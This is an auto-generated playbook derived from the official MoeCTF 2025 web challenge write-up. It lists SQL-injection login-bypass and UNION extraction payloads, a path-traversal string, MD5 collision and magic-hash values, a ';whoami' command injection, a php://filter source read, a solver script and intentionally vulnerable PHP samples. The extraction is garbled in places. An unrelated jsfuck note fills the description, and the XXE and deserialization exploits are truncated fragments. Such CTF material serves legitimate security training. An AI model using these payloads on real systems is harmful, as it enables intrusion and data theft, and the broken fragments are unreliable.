# MoeCTF2025 官方 WriteUp

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-1B07C18DAC95A326`
> Repository: XDSEC/MoeCTF_2025
> Original path: official_writeups/Web/Writeup.md
> Source: https://github.com/XDSEC/MoeCTF_2025/blob/da9e708029f4666da270064c5776ddd29c61dd6f/official_writeups/Web/Writeup.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** MoeCTF 2025
**Difficulty:** 

## Description

下载附件，查询可知是jsfuck编码。 预期解1： 控制台输入 预期解2： 找到在线jsfuck解码网站

## Concept

下载附件，查询可知是jsfuck编码。 预期解1： 控制台输入 预期解2： 找到在线jsfuck解码网站

## Objective

Reproduce the documented solution for MoeCTF2025 官方 WriteUp and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 05 第五章 打上门来！
- 06 第六章 藏经禁制？玄机初探！
- 07 第七章 灵蛛探穴与阴阳双生符
- 07 第七章 灵蛛探穴与阴阳双生符 (command 2)

## Tools

burpsuite, python, file, nslookup

## Phases

### analysis: 05 第五章 打上门来！

简单的目录穿越

**Expected:** ../../../../flag

### analysis: 06 第六章 藏经禁制？玄机初探！

经典mysql绕过登录

Documented artifact:
1' OR 1=1 #

### analysis: 07 第七章 灵蛛探穴与阴阳双生符

根据省流拿到根目录文件/robots.txt

Documented artifact:
User-agent: *
Disallow: /flag.php

### analysis: 07 第七章 灵蛛探穴与阴阳双生符 (command 2)

根据省流拿到根目录文件/robots.txt

```php
<?php
highlight_file(__FILE__);
$flag = getenv('FLAG');

$a = $_GET["a"] ?? "";
$b = $_GET["b"] ?? "";

if($a == $b){
    die("error 1");
}

if(md5($a) != md5($b)){
    die("error 2");
}

echo $flag;
```

### analysis: 07 第七章 灵蛛探穴与阴阳双生符 (command 3)

根据省流拿到根目录文件/robots.txt

Documented artifact:
# 强相等
/?a=TEXTCOLLBYfGiJUETHQ4hEcKSMd5zYpgqf1YRDhkmxHkhPWptrkoyz28wnI9V0aHeAuaKnak
 &b=TEXTCOLLBYfGiJUETHQ4hAcKSMd5zYpgqf1YRDhkmxHkhPWptrkoyz28wnI9V0aHeAuaKnak
# 弱相等
/?a=QNKCDZO
 &b=240610708

### analysis: 08 第八章 天衍真言，星图显圣

利用UNION，SELECT，FROM读取MySQL数据库内容

Documented artifact:
1' UNION SELECT 1,2 #
# 回显 Welcome 1

1' union select table_name,2 from information_schema.tables where table_schema=database() #
# 回显 Welcome flag

1' union select column_name,2 from information_schema.columns where table_name='flag' #
# 回显 Welcome value

1' union select value,2 from flag #

### flag_recovery: 摸金偶遇FLAG，拼尽全力难战胜

编写Python脚本即可获得。 exp:

```python
import requests
import time

session = requests.Session()

resp = session.get("http://127.0.0.1:32523/get_challenge?count=9")

challenge = resp.json()
time.sleep(1) 

challenge['answers'] = challenge['numbers']
challenge.pop('numbers')

resp = session.post("http://127.0.0.1:32523/verify", json=challenge)
print(resp.text)
```

### analysis: 09 第九章 星墟禁制·天机问路

核心源代码为

```php
<?php
$cmd = $_GET['url'];
system("nslookup " . $cmd);
```

### analysis: 09 第九章 星墟禁制·天机问路 (command 2)

核心源代码为

Documented artifact:
?url=;whoami		// 回显 root

### analysis: 10 第十章 天机符阵

XXE注入 payload: 10 第十章 天机符阵_revenge只需改动file://

Documented artifact:

]>
&abc;

### analysis: 11 第十一章 千机变·破妄之眼

参数爆破，可以使用BurpSuite的Intruder进行Payload爆破，令参数等于参数名即可 具体参数可以使用Python生成 参数爆破正确会接收到如下响应 我们需要通过编码将他们显示出来

```bash
find.php?file=php://filter/convert.base64-encode/resource=flag.php
```

**Expected:** HTTP/1.1 302 Found
Location: find.php

### analysis: 17 第十七章：星骸迷阵·神念重构

PHP反序列化 exp:

```php
a);
    }
}
if(isset($_GET['a'])) {
    unserialize($_GET['a']);
}
```

## Source

- Repository: `XDSEC/MoeCTF_2025`
- Path: `official_writeups/Web/Writeup.md`
- Commit: `da9e708029f4666da270064c5776ddd29c61dd6f`
- URL: https://github.com/XDSEC/MoeCTF_2025/blob/da9e708029f4666da270064c5776ddd29c61dd6f/official_writeups/Web/Writeup.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
